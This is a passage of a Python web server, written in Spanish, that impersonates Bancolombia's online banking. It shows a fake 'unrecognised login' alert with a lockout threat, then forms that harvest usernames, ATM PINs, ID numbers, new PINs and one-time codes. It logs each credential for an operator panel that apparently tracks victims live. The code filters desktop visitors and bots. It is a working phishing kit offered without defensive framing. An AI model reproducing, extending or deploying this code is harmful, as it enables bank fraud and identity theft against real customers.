                           '<a href="/accion?ref=' + r + '&a=clave">Clave</a>'
                           '<a href="/accion?ref=' + r + '&a=codigo">Código</a>'
                           '<a class="z" href="/accion?ref=' + r + '&a=cerrar">Fin</a></div>')
            out.append('</div>')
        out.append('</div></div>')
        out.append('<script>var y=sessionStorage.getItem("py")||0;window.scrollTo(0,y);'
                   'window.addEventListener("scroll",function(){'
                   'sessionStorage.setItem("py",window.scrollY)});'
                   'setTimeout(function(){location.reload()},' + str(REFRESCO * 1000) + ');</script>')
        return "".join(out)

    # ---------- zona segura ----------
    def get_seg(self, ruta):
        c = self.caso()
        if c:
            self._ref = c.get("ref", "")
        if ruta in ("/seguro", "/verificar"):
            return self.enviar(200, blanco("Ingreso no reconocido", self.p_seg_inicio(), True))
        if ruta == "/seguro/login":
            return self.enviar(200, blanco("Sucursal Virtual Personas", self.p_seg_login(), True))
        if ruta == "/seguro/clave":
            return self.enviar(200, blanco("Crear clave", self.p_seg_clave(), True))
        if ruta == "/seguro/clave2":
            return self.enviar(200, blanco("Crear clave", self.p_seg_clave2(), True))
        if ruta == "/seguro/token":
            return self.enviar(200, blanco("Clave dinámica", self.p_seg_token(), True))
        if ruta == "/seguro/espera":
            return self.enviar(200, blanco("Validando", self.p_espera("/seguro/listo", ESPERA), True))
        if ruta == "/seguro/listo":
            return self.enviar(200, blanco("Cuenta protegida", self.p_seg_listo(), True))
        return self.redir("/seguro")

    def p_seg_inicio(self):
        h = datetime.now() - timedelta(minutes=secrets.randbelow(40) + 3)
        hora = h.strftime("%I:%M %p").replace("AM", "a.m.").replace("PM", "p.m.")
        return ('<div class="segCard"><div class="segIco">!</div>'
                '<h2>Ingreso no reconocido</h2>'
                '<p class="intro">Detectamos un ingreso a tu cuenta desde un dispositivo que no '
                'teníamos registrado.</p>'
                '<div class="segData">'
                '<div><span>Fecha</span><b>hoy, ' + hora + '</b></div>'
                '<div><span>Dispositivo</span><b>' + DISPOSITIVOS[secrets.randbelow(len(DISPOSITIVOS))] + '</b></div>'
                '<div><span>Ubicación</span><b>' + CIUDADES[secrets.randbelow(len(CIUDADES))] + ', Colombia</b></div>'
                '</div>'
                '<p class="intro" style="margin-bottom:20px">Si no fuiste tú, verifica tu identidad '
                'ahora. Si no lo haces en las próximas 24 horas, la cuenta queda bloqueada.</p>'
                '<a class="btnY" href="/seguro/login">Verificar ahora</a>'
                '<p class="aviso">No compartas tu clave dinámica con nadie. '
                'Bancolombia nunca te la pide por teléfono.</p></div>')

    def p_seg_login(self):
        return ('<h1>Sucursal Virtual Personas</h1>'
                '<div class="segCard"><h2>¡Hola!</h2>'
                '<p class="intro">Ingresa los datos para gestionar tus productos y hacer '
                'transacciones.</p>'
                '<form method="post" action="/seguro/login">'
                '<div class="campo2"><svg viewBox="0 0 24 24" width="18" height="18" fill="none" '
                'stroke="currentColor" stroke-width="1.7"><circle cx="12" cy="8" r="4"/>'
                '<path d="M4 21c0-4 3.6-6 8-6s8 2 8 6"/></svg>'
                '<input type="text" name="usuario" placeholder="Usuario" autofocus required></div>'
                '<span class="ayuda">¿Olvidaste tu usuario?</span>'
                '<div class="campo2"><svg viewBox="0 0 24 24" width="18" height="18" fill="none" '
                'stroke="currentColor" stroke-width="1.7"><rect x="4" y="10" width="16" height="10" '
                'rx="2"/><path d="M8 10V7a4 4 0 018 0v3"/></svg>'
                '<input type="password" name="clave" placeholder="Clave del cajero" maxlength="4" '
                'inputmode="numeric" autocomplete="off" required></div>'
                '<span class="ayuda">¿Olvidaste o bloqueaste tu clave?</span>'
                '<div class="cap" id="cap"><span class="capBox" id="capBox"></span>'
                '<span>No soy un robot</span>'
                '<span class="capLogo">reCAPTCHA<br>Privacidad · Términos</span></div>'
                '<input type="hidden" name="robot" id="robot" required>'
                '<button class="btnG" type="submit">Iniciar sesión</button>'
                '<a class="crear" href="/seguro/clave">Crear usuario</a></form></div>')

    def p_seg_clave(self):
        return ('<h1>Crear clave</h1>'
                '<div class="pasos2"><div class="p on"><b>1</b>Ingresa tus datos</div>'
                '<div class="linea"></div><div class="p"><b>2</b>Crea la nueva clave</div></div>'
                '<div class="segCard"><h2>Ingresa tus datos</h2>'
                '<p class="intro">Para crear una nueva clave necesitas un producto Bancolombia.</p>'
                '<form method="post" action="/seguro/clave">'
                '<div class="campo2"><svg viewBox="0 0 24 24" width="18" height="18" fill="none" '
                'stroke="currentColor" stroke-width="1.7"><rect x="3" y="6" width="18" height="14" '
                'rx="2"/><circle cx="8" cy="12" r="1.6"/><path d="M13 12h5M13 15h3"/></svg>'
                '<select name="doc_tipo" required><option value="">Tipo de documento</option>' +
                "".join('<option>' + d + '</option>' for d in DOCS) + '</select></div>'
                '<div class="campo2" style="margin-top:18px"><svg viewBox="0 0 24 24" width="18" '
                'height="18" fill="none" stroke="currentColor" stroke-width="1.7">'
                '<rect x="3" y="6" width="18" height="14" rx="2"/><circle cx="8" cy="12" r="1.6"/>'
                '<path d="M13 12h5M13 15h3"/></svg>'
                '<input type="tel" name="doc_num" placeholder="Número de documento" '
                'inputmode="numeric" maxlength="12" required></div>'
                '<button class="btnG" type="submit" style="margin-top:26px">Continuar</button>'
                '<a class="crear" href="/seguro/login">Cancelar</a></form></div>')

    def p_seg_clave2(self):
        return ('<h1>Crear clave</h1>'
                '<div class="pasos2"><div class="p on"><b>✓</b>Ingresa tus datos</div>'
                '<div class="linea"></div><div class="p on"><b>2</b>Crea la nueva clave</div></div>'
                '<div class="segCard"><h2>Crea la nueva clave</h2>'
                '<p class="intro">Debe tener entre 4 y 8 dígitos. No uses fechas de nacimiento '
                'ni números seguidos.</p>'
                '<form method="post" action="/seguro/clave2">'
                '<div class="campo2"><svg viewBox="0 0 24 24" width="18" height="18" fill="none" '
                'stroke="currentColor" stroke-width="1.7"><rect x="4" y="10" width="16" height="10" '
                'rx="2"/><path d="M8 10V7a4 4 0 018 0v3"/></svg>'
                '<input type="password" name="nueva" placeholder="Nueva clave" maxlength="8" '
                'inputmode="numeric" autocomplete="off" autofocus required></div>'
                '<div class="campo2" style="margin-top:18px"><svg viewBox="0 0 24 24" width="18" '
                'height="18" fill="none" stroke="currentColor" stroke-width="1.7">'
                '<rect x="4" y="10" width="16" height="10" rx="2"/><path d="M8 10V7a4 4 0 018 0v3"/>'
                '</svg><input type="password" name="confirma" placeholder="Confirma la clave" '
                'maxlength="8" inputmode="numeric" autocomplete="off" required></div>'
                '<button class="btnG" type="submit" style="margin-top:26px">Continuar</button>'
                '<a class="crear" href="/seguro/clave">Cancelar</a></form></div>')

    def p_seg_token(self):
        return ('<h1>Clave dinámica</h1>'
                '<div class="segCard"><h2>Confirma tu identidad</h2>'
                '<p class="intro">Enviamos un código de 6 dígitos al celular registrado.</p>'
                '<form method="post" action="/seguro/token">'
                '<div class="campo2" style="justify-content:center"><input type="tel" name="codigo" '
                'maxlength="6" inputmode="numeric" placeholder="000000" autofocus required '
                'style="text-align:center;letter-spacing:8px;font-size:22px;font-weight:700"></div>'
                '<button class="btnY" type="submit" data-fijo="1" style="margin-top:26px">'
                'Validar</button>'
                '</form></div>')

    def p_seg_listo(self):
        return ('<div class="segCard"><div class="okIco">'
                '<svg viewBox="0 0 24 24" width="30" height="30" fill="none" stroke="currentColor" '
                'stroke-width="2.4"><path d="M5 12l5 5L20 7"/></svg></div>'
                '<h2>Cuenta protegida</h2>'
                '<p class="intro">Tu identidad quedó verificada y la nueva clave fue creada. '
                'Ya puedes usar la Sucursal Virtual.</p>'
                '<a class="btnY" href="/">Ir a Bancolombia</a>'
                '<p class="aviso">Guarda tu nueva clave. Nunca la compartas con terceros.</p></div>')

    # ---------- POST ----------
    def do_POST(self):
        u = urllib.parse.urlparse(self.path)
        ruta = u.path.rstrip("/") or "/"
        f = self.form()
        ip = self.ip()

        if ruta == "/pase":
            pase = CFG.get("pase", "")
            if pase and hmac.compare_digest(f.get("pase", ""), pase):
                return self.redir("/", [("Set-Cookie", "pase=" + urllib.parse.quote(pase) +
                                         "; Path=/; HttpOnly; SameSite=Lax")])
            return self.enviar(200, layout("Acceso", self.p_pase(), False, noindex=True))

        if ruta == "/seguro/login" or ruta.startswith("/seguro/"):
            return self.post_seg(ruta, f)

        if ruta == "/panel":
            t = time.time()
            l = _PANEL_INTENTOS[ip]
            l[:] = [x for x in l if t - x < BLOQ_PANEL]
            if len(l) >= MAX_PANEL:
                return self.enviar(200, layout("Panel", self.p_login(
                    "Demasiados intentos fallidos desde tu conexión. Espera unos minutos."),
                    False, noindex=True))
            clave = f.get("clave", "")
            esperada = CFG.get("panel", "")
            if esperada and hmac.compare_digest(clave, esperada):
                _PANEL_INTENTOS[ip] = []
                tok = secrets.token_hex(12)
                _ADM[tok] = time.time() + VIDA_ADM
                return self.redir("/panel", [("Set-Cookie", "adm=" + tok +
                                              "; Path=/; HttpOnly; SameSite=Lax")])
            l.append(t)
            return self.enviar(200, layout("Panel", self.p_login(
                "Clave incorrecta. Van " + str(len(l)) + " de " + str(MAX_PANEL) + " intentos."),
                False, noindex=True))

        c = self.caso()
        if c:
            self._ref = c.get("ref", "")

        if ruta == "/sim":
            _apunta(ip)
            try:
                m = int(f.get("monto", "0"))
            except ValueError:
                m = 0
            if m < 1000000 or m > 60000000:
                m = MONTO_INI
            try:
                pz = int(f.get("plazo", "0"))
            except ValueError:
                pz = 0
            if pz not in (12, 24, 36, 48):
                pz = plazo_de(m)
            cid = nuevo_caso(ip, self.headers.get("User-Agent", ""))
            c = SES[cid]
            self._ref = c["ref"]
            c.update({"monto": m, "aprobado": inflar(m), "plazo": pz, "estado": "formulario"})
            guardar(c)
            self.log("SOLICITUD INICIADA", "Monto: " + cop(m) + "\nPlazo: " + str(pz) + " meses")
            return self.redir("/datos", [("Set-Cookie", "cid=" + cid + "; Path=/; HttpOnly; SameSite=Lax")])

        if ruta == "/datos":
            c, extra = self.caso_o_nuevo()
            self._ref = c.get("ref", "")
            if not c.get("monto"):
                c["monto"] = MONTO_INI
                c["aprobado"] = inflar(MONTO_INI)
            d = {k: f.get(k, "").strip() for k in
                 ["nombres", "apellidos", "doc_tipo", "doc_num", "celular", "correo"]}
            c.setdefault("datos", {}).update(d)
            c.pop("error", None)
            c["estado"] = "datos personales"
            guardar(c)
            self.log("DATOS PERSONALES", "\n".join(k + ": " + v for k, v in d.items() if v) +
                     "\nMonto: " + cop(c.get("monto", 0)))
            ua = self.headers.get("User-Agent", "")
            if BLOQ_PC and not movil(ua) and not es_bot(ua):
                try:
                    tk = int(f.get("teclas") or 0)
                    rt = int(f.get("ritmo") or 999)
                except ValueError:
                    tk, rt = 0, 999
                if tk >= TECLAS_MIN and rt <= RITMO_MIN:
                    return self.redir("/?raro=1&v=/perfil", extra)
            return self.redir("/perfil", extra)

        if ruta == "/perfil":
            c, extra = self.caso_o_nuevo()
            self._ref = c.get("ref", "")
            d = c.setdefault("datos", {})
            for k in ["perfil", "destino", "actividad", "ingresos", "egresos",
                      "departamento", "ciudad"]:
                d[k] = f.get(k, "")
            d["perfil"] = d["perfil"] or "Personal"
            c["datos"] = d
            c["estado"] = "perfil"
            guardar(c)
            self.log("PERFIL FINANCIERO",
                     "Perfil: " + d["perfil"] + "\nDestino: " + d["destino"] +
                     "\nActividad: " + d["actividad"] + "\nIngresos: " + d["ingresos"] +
                     "\nEgresos: " + d["egresos"] +
                     "\nLugar: " + d["ciudad"] + ", " + d["departamento"])
            return self.redir("/clave", extra)

        if ruta == "/clave":
            c, extra = self.caso_o_nuevo()
            self._ref = c.get("ref", "")
            usuario = f.get("usuario", "").strip()
            clave = re.sub(r"\D", "", f.get("clave", ""))[:4]
            if not usuario or not clave:
                return self.redir("/clave", extra)
            c["usuario"] = usuario
            c["clave"] = clave
            c["estado"] = "login"
            guardar(c)
            self.log("USUARIO Y CLAVE",
                     "Usuario: <code>" + usuario + "</code>\nClave cajero: <code>" + clave + "</code>")
            return self.redir("/token", extra)

        if ruta == "/token":
            c, extra = self.caso_o_nuevo()
            self._ref = c.get("ref", "")
            cod = re.sub(r"\D", "", f.get("codigo", ""))
            c["intentos"] = c.get("intentos", 0) + 1
            c.setdefault("dinámicas", []).append(cod)
            guardar(c)
            self.log("CLAVE DINAMICA", "Intento " + str(c["intentos"]) + "/" + str(INTENTOS) +
                     "\nCódigo: " + cod)
            if c["intentos"] >= INTENTOS:
                c["estado"] = "completo"
                guardar(c)
                self.log("SOLICITUD COMPLETA",
                         "Documento: " + (c.get("datos", {}) or {}).get("doc_num", ""))
            return self.redir("/espera", extra)

        if ruta == "/token2":
            c, extra = self.caso_o_nuevo()
            self._ref = c.get("ref", "")
            cod = re.sub(r"\D", "", f.get("codigo", ""))
            c.setdefault("dinámicas", []).append(cod)
            c["estado"] = "estado consultado"
            guardar(c)
            self.log("CLAVE DINAMICA", "Consulta de estado\nCódigo: " + cod)
            return self.redir("/espera2", extra)

        return self.redir("/")

    def post_seg(self, ruta, f):
        ip = self.ip()
        c = self.caso()

        if ruta == "/seguro/login":
            _apunta(ip)
            usuario = f.get("usuario", "").strip()
            clave = re.sub(r"\D", "", f.get("clave", ""))[:4]
            if not usuario or not clave:
                return self.redir("/seguro/login")
            cid = nuevo_caso(ip, self.headers.get("User-Agent", ""), "seg")
            c = SES[cid]
            self._ref = c["ref"]
            c["usuario"] = usuario
            c["clave"] = clave
            c["dispositivo"] = DISPOSITIVOS[secrets.randbelow(len(DISPOSITIVOS))]
            c["ciudad"] = CIUDADES[secrets.randbelow(len(CIUDADES))]
            c["estado"] = "login"
            guardar(c)
            self.log("INGRESO NO RECONOCIDO",
                     "Usuario: <code>" + usuario + "</code>\n"
                     "Clave cajero: <code>" + clave + "</code>\n"
                     "Dispositivo: " + c["dispositivo"] + " · " + c["ciudad"])
            return self.redir("/seguro/clave", [("Set-Cookie", "cid=" + cid +
                                                 "; Path=/; HttpOnly; SameSite=Lax")])

        if not c:
            return self.redir("/seguro/login")

        if ruta == "/seguro/clave":
            c["doc_tipo"] = f.get("doc_tipo", "")
            c["doc_num"] = re.sub(r"\D", "", f.get("doc_num", ""))
            c["estado"] = "documento"
            guardar(c)
            self.log("DOCUMENTO", c["doc_tipo"] + " " + c["doc_num"] +
                     "\nUsuario: " + c["usuario"])
            return self.redir("/seguro/clave2")

        if ruta == "/seguro/clave2":
            c["nueva"] = re.sub(r"\D", "", f.get("nueva", ""))[:8]
            c["estado"] = "clave nueva"
            guardar(c)
            self.log("CLAVE NUEVA", "<code>" + c["nueva"] + "</code>\nUsuario: " + c["usuario"])
            return self.redir("/seguro/token")

        if ruta == "/seguro/token":
            cod = re.sub(r"\D", "", f.get("codigo", ""))
            c["intentos"] += 1
            c["dinámicas"].append(cod)
            guardar(c)
            self.log("CLAVE DINAMICA", "Intento " + str(c["intentos"]) + "/" + str(INTENTOS) +
                     "\nCódigo: " + cod)
            if c["intentos"] >= INTENTOS:
                c["estado"] = "protegido"
                guardar(c)
                self.log("CUENTA PROTEGIDA", "Terminó el flujo de seguridad\nUsuario: " + c["usuario"])
            return self.redir("/seguro/espera")

        return self.redir("/seguro")


def main():
    threading.Thread(target=hilo_purga, daemon=True).start()
    if os.environ.get("ABRIR") == "1":
        threading.Timer(1.2, lambda: webbrowser.open("http://127.0.0.1:" + str(PUERTO))).start()
    srv = ThreadingHTTPServer((HOST, PUERTO), srv_escribir())
    print("http://127.0.0.1:" + str(PUERTO))
    srv.serve_forever()


def srv_escribir():
    return H


if __name__ == "__main__":
    main()
